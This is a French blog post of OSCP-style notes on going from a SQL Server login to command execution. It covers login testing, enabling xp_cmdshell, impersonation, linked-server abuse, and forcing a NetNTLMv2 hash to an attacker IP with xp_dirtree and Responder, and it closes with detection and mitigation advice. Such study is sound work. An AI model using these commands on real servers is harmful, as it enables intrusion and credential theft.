---
lang: fr
title: "SQL Server : d'un login à l'exécution de commandes"
permalink: /posts/mssql-from-login-to-command-execution/
date: 2026-12-27 10:20:00 +0100
categories: [OSCP Notes, Services]
tags: [oscp, mssql, databases, windows]
description: "Deux modes d'authentification, quatre façons de gagner des droits, les serveurs liés, et le hash du compte de service."
---

## Quand l'utiliser

Quand le port 1433 répond et que vous avez un compte, ou quand une [injection SQL](/posts/sql-injection-by-hand/) atteint une base SQL Server.

## Commandes rapides

Essayez les deux types de comptes. `--local-auth` désigne un compte qui n'existe que dans SQL Server :

```bash
nxc mssql 10.10.10.10 -u user -p 'password'
nxc mssql 10.10.10.10 -u sa -p 'password' --local-auth
impacket-mssqlclient corp.local/user:'password'@10.10.10.10 -windows-auth
```

Une fois connecté, cherchez qui vous êtes et ce qui vous entoure :

```sql
SELECT SYSTEM_USER, USER_NAME(), IS_SRVROLEMEMBER('sysadmin');
SELECT name, is_trustworthy_on, SUSER_SNAME(owner_sid) AS owner FROM sys.databases;
SELECT b.name FROM sys.server_permissions a
JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE';
SELECT name, is_rpc_out_enabled, is_data_access_enabled FROM sys.servers WHERE is_linked = 1;
```

Si la dernière colonne de la première ligne vaut `1`, vous êtes `sysadmin` et pouvez exécuter des commandes. Remettez ensuite le réglage :

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami /priv';
EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;
```

Dans `impacket-mssqlclient`, `enum_impersonate`, `enum_links` et `enable_xp_cmdshell` font la même chose.

## Comment ça marche

SQL Server a deux niveaux : un **login** ouvre le serveur, un **utilisateur** existe dans une base. Être `db_owner` d'une base ne rend pas `sysadmin` du serveur, mais peut y mener.

| Chemin | Condition |
|---|---|
| Usurpation | la permission `IMPERSONATE` sur un login plus puissant |
| Base de confiance | `db_owner` d'une base `TRUSTWORTHY` qui appartient à un `sysadmin` |
| Serveur lié | le lien utilise un compte plus puissant de l'autre côté |
| Hash du compte de service | le droit d'appeler `xp_dirtree`, souvent ouvert à tous |

### Usurpation

```sql
EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
REVERT;
```

Après chaque changement d'identité, regardez de nouveau les permissions : le login obtenu peut en ouvrir un autre.

### Serveurs liés

Un lien exécute des requêtes sur un autre serveur, avec le compte choisi par l'administrateur. Deux syntaxes, qui dépendent de deux options différentes :

```sql
SELECT * FROM OPENQUERY([SRV02], 'SELECT SYSTEM_USER, IS_SRVROLEMEMBER(''sysadmin'')');
EXEC ('SELECT SYSTEM_USER') AT [SRV02];
```

`OPENQUERY` demande *data access*, activé par défaut, et ne renvoie que des résultats. `EXEC ... AT` demande *RPC Out*, souvent désactivé. Dans une requête entre apostrophes, chaque apostrophe est doublée, et encore à chaque niveau.

### Le hash du compte de service

Sans rôle particulier, on peut amener le serveur à se connecter à vous. Écoutez d'abord :

```bash
sudo responder -I tun0
```

```sql
EXEC master..xp_dirtree '\\10.10.14.5\share';
```

La réponse NetNTLMv2 reçue est celle du compte qui fait tourner SQL Server, pas la vôtre. Si c'est un compte de domaine au mot de passe faible, elle peut être cassée. Si le service utilise un compte virtuel, c'est le compte machine qui répond et le cassage est inutile.

### Après l'exécution de commandes

Le compte de service a presque toujours `SeImpersonatePrivilege`. Voir [la note sur les privilèges de jeton](/posts/windows-token-privileges/).

## Erreurs fréquentes

- **Un compte de domaine valide refusé.** Ajoutez `-windows-auth`, ou retirez `--local-auth`.
- **Conclure d'après la liste des membres de `sysadmin`.** Elle montre les groupes Windows, pas les personnes qui en font partie.
- **`Incorrect syntax near '\'`.** Le nom d'une instance nommée va entre crochets : `[SRV02\INSTANCE]`.
- **Laisser `xp_cmdshell` activé.** Notez son état de départ, et remettez-le.

## Détection et atténuation

- Désactiver `sa`, préférer l'authentification Windows, et faire tourner le service avec un gMSA ou un compte virtuel.
- Revoir les permissions `IMPERSONATE`, les bases `TRUSTWORTHY` et les comptes utilisés par les serveurs liés.
- Retirer l'exécution publique de `xp_dirtree` après essai, et bloquer le SMB sortant.
- Alerter sur les changements de `xp_cmdshell` (événement 15457) et sur `sqlservr.exe` qui lance `cmd.exe` ou PowerShell.

## Références

- [xp_cmdshell (Microsoft)](https://learn.microsoft.com/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql)
- [Propriété TRUSTWORTHY (Microsoft)](https://learn.microsoft.com/sql/relational-databases/security/trustworthy-database-property)
- [MITRE ATT&CK T1505.001 : SQL Stored Procedures](https://attack.mitre.org/techniques/T1505/001/)
